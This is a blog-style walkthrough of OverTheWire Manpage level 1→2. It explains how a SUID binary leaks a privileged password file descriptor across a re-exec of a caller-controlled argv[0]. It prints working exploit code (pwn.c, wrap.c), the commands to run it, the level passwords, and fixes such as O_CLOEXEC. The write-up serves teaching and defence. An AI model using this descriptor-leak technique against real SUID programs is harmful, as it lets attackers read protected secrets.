---
title: "OverTheWire Manpage — Level 1 → 2"
description: "A step by step tutorial for OverTheWire Manpage Level 1 → 2."
pubDate: "2025-05-28"
slug: "overTheWire-Manpage-Level-1-to-2"
category: "Pwn"
series: "manpage"
seriesOrder: 2
difficulty: "Advanced"
tags: ["overthewire", "pwn", "linux", "race-condition", "suid", "ssh"]
officialUrl: "https://overthewire.org/wargames/manpage/manpage2.html"
comments: true
readingTime: 5
---

## Login

Use the **manpage1** account from the previous level.

```bash
ssh manpage1@manpage.labs.overthewire.org -p 2224
# password: febiukovie
```

---

## Goal

The binary checks the password against `/etc/manpage_pass/manpage3`. If the check fails, it drops privileges and **restarts itself** with `execl(argv[0], ...)`. The bug: it never closes the opened file before restarting. Our goal is to exploit this and read the password from the still‑open file descriptor.

## Given program

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <stdlib.h>

#define PWFILE "/etc/manpage_pass/manpage3"

int main(int argc, char *argv[])
{
    FILE *f;
    char *p;
    char pass[32];
    char buf[2];

    f = fopen(PWFILE, "r");
    fgets(pass, sizeof pass, f);
    pass[strlen(pass)-1] = '\0';

    p = getpass("password: ");

    if(!strcmp(p, pass)) {
        system("sh");
        exit(0);
    }

    setuid(getuid());

    if(!argv[1]) {
        argv[1] = buf;
        buf[0] = '\0';
    }

    if(argv[1][0]++ >= 2) exit(0);

    argv[1][1] = '\0';
    execl(argv[0], argv[0], argv[1], 0);
    return 0;
}
```

## Kernel internals: file descriptors, `execve`, and `argv[0]`

This level is a textbook example of how POSIX file descriptor semantics interact badly with SUID privilege drops and untrusted `argv[0]` values:

1. **Per-process file descriptor table:** When a program opens `/etc/manpage_pass/manpage3` with `fopen(PWFILE, "r")`, glibc calls `openat()`/`open()` and the kernel returns the lowest available file descriptor. Because `0` (`stdin`), `1` (`stdout`), and `2` (`stderr`) are already allocated, `PWFILE` lands on **FD `3`**, backed by a kernel `struct file` entry that records the file mode (`O_RDONLY`), current seek offset, and inode reference.
2. **Permission checks happen at `open()`, not `read()`:** Notice the order of operations in `main()`. `fopen()` runs *before* `setuid(getuid())`, while the process still holds `euid = manpage3`. Once the kernel creates the open file description on FD `3`, dropping `euid` back to `manpage1` does **not** revoke access to FD `3`—subsequent `read(3, ...)` calls succeed because the kernel already authorized the descriptor at open time.
3. **Descriptors survive `execve()` by default:** When `manpage2` calls `execl(argv[0], ...)`, the kernel replaces the process's memory image, **but keeps its file descriptor table intact** unless a descriptor carries the `FD_CLOEXEC` (close-on-exec) flag. Because `manpage2` never calls `fclose(f)` on the wrong-password branch and standard `fopen(..., "r")` does not set `O_CLOEXEC`, FD `3` passes straight into the new process.
4. **Trusting `argv[0]`:** `execl(argv[0], ...)` assumes `argv[0]` points to `/manpage/manpage2`, so it can re-run itself up to three times (`argv[1][0]++ >= 2`). In reality, `argv[0]` is an arbitrary string supplied by the parent process via `execve()`. Setting `argv[0] = "./pwn"` hijacks the re-exec target:

```text
[wrap]
  |-- execve("/manpage/manpage2", {"./pwn", NULL}, {NULL})
         |
         v
[manpage2 (euid = manpage3)]
  |-- fd 3 = fopen("/etc/manpage_pass/manpage3", "r")  (no FD_CLOEXEC!)
  |-- fgets() advances fd 3's file offset to EOF
  |-- wrong password -> setuid(getuid()) drops euid to manpage1
  |-- execl(argv[0], ...)  --> executes "./pwn" with fd 3 STILL OPEN!
         |
         v
[pwn (euid = manpage1)]
  |-- lseek(3, 0, SEEK_SET) rewinds shared file offset from EOF to 0
  |-- read(3, pass, 32) reads the manpage3 password
```

That `lseek(3, 0, SEEK_SET)` step in `pwn.c` is essential: the child inherits the *exact same* kernel `struct file` offset that `fgets()` just advanced to the end of the file, so reading without rewinding would return `0` bytes (EOF).

## Approach

1. Notice the **file is never closed**, so the file descriptor is inherited by the next process.
2. The restart executes `argv[0]`. If we control `argv[0]`, we can make it execute our **helper binary**.
3. That helper binary can read fd `3` (stdin=0, stdout=1, stderr=2 → next fd is 3) to extract the password.

## Helper: read password from fd 3

```c
// pwn.c
#include <fcntl.h>
#include <unistd.h>
#include <sys/stat.h>
#include <string.h>
#include <stdlib.h>
#include <stdio.h>

int main(){
    char pass[32];
    if(lseek(3, 0, SEEK_SET) == -1){ puts("lseek error"); return -1; }
    if(read(3, pass, sizeof(pass)) == -1){ puts("read error"); return -1; }
    pass[strlen(pass)-1] = '\0';
    printf("Got the password %s\n", pass);
}
```

## Wrapper: run target with `argv[0] = ./pwn`

```c
// wrap.c
#include <unistd.h>
#include <signal.h>
#include <string.h>

int main(){
    char* argv[] = {"./pwn", NULL};
    char* envp[] = { NULL };
    execve("/manpage/manpage2", argv, envp);
    return 0;
}
```

## Exploit Steps

```bash
cc -o pwn pwn.c
cc -o wrap wrap.c

./wrap
# When prompted for "password:", type anything
# Program fails, restarts, executes ./pwn which inherits fd 3 and prints password
```

Output:

```
Got the password ailaifeipu
```

Now we can use this password to SSH into the next level.

### Why this works

* File descriptors remain open across `exec` unless explicitly closed.
* The program calls `execl(argv[0], ...)`. Since we force `argv[0] = ./pwn`, it runs our helper instead.
* Our helper seeks and reads fd 3 to extract the secret.

## Companion inspection: tracing descriptors and symbols

You can verify both the missing `FD_CLOEXEC` behavior and the `execve` chain using `readelf` and `strace`:

```bash
readelf -s /manpage/manpage2 | grep -E 'fopen|fclose|fcntl|execl'
strace -f -e trace=openat,close,execve,setuid ./wrap
```

* `readelf -s` (or `nm -u /manpage/manpage2`) lets you check dynamic symbols: you will see `fopen` and `execl`, with no `fclose` before `execl` and no `fcntl` call to apply `FD_CLOEXEC`.
* **SUID caveat with `strace`:** Because the kernel suppresses the SUID bit when a non-root user runs a binary under `ptrace`/`strace`, `openat("/etc/manpage_pass/manpage3")` will fail with `EACCES` inside `strace` (and `fgets` may segfault on a `NULL` `FILE*`). Even so, running `strace -f` on a local test copy—or inspecting `/proc/<pid>/fd` on a normal non-SUID process—shows how FD `3` persists cleanly across `execve`.
* **Small C hygiene note:** In `pwn.c`, `read(3, pass, sizeof(pass))` reads raw bytes without adding a `\0` terminator; zero-initializing `char pass[32] = {0};` avoids reading stray stack bytes if you reuse that helper pattern on other targets.

## How modern Linux prevents descriptor leaks

Eliminating leaked privileged descriptors relies on three defensive practices:

1. **Close-on-exec by default (`O_CLOEXEC`):** Modern C and POSIX code opens sensitive files with `"re"` (`fopen(PWFILE, "re")`, a glibc/POSIX.1-2024 mode flag) or `open(..., O_RDONLY | O_CLOEXEC)` / `fcntl(fd, F_SETFD, FD_CLOEXEC)`. The kernel then closes the descriptor automatically during `execve()`, even if an error path forgets `fclose()`.
2. **Explicit cleanup before `exec`:** Close sensitive files immediately after reading them (`fclose(f)`) and scrub secret buffers from memory (`explicit_bzero`) before dropping privileges or spawning child processes.
3. **Never pass `argv[0]` to `exec*()`:** `argv[0]` is caller-controlled input, not a trusted binary path. Self-re-execution should use a fixed canonical path (or validate `/proc/self/exe` carefully) rather than trusting `argv[0]`.

## Troubleshooting quick tips

* Ensure `./pwn` exists and is executable in the working directory.
* Trigger the failure path by entering a wrong password once.
* Use `strace -f ./wrap` to confirm fd 3 is inherited if nothing prints.

---

**Congrats 🎉** You’re now through **Level 1 → 2** — time to keep going for **Level 2 → 3**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/protections/sui.gif)
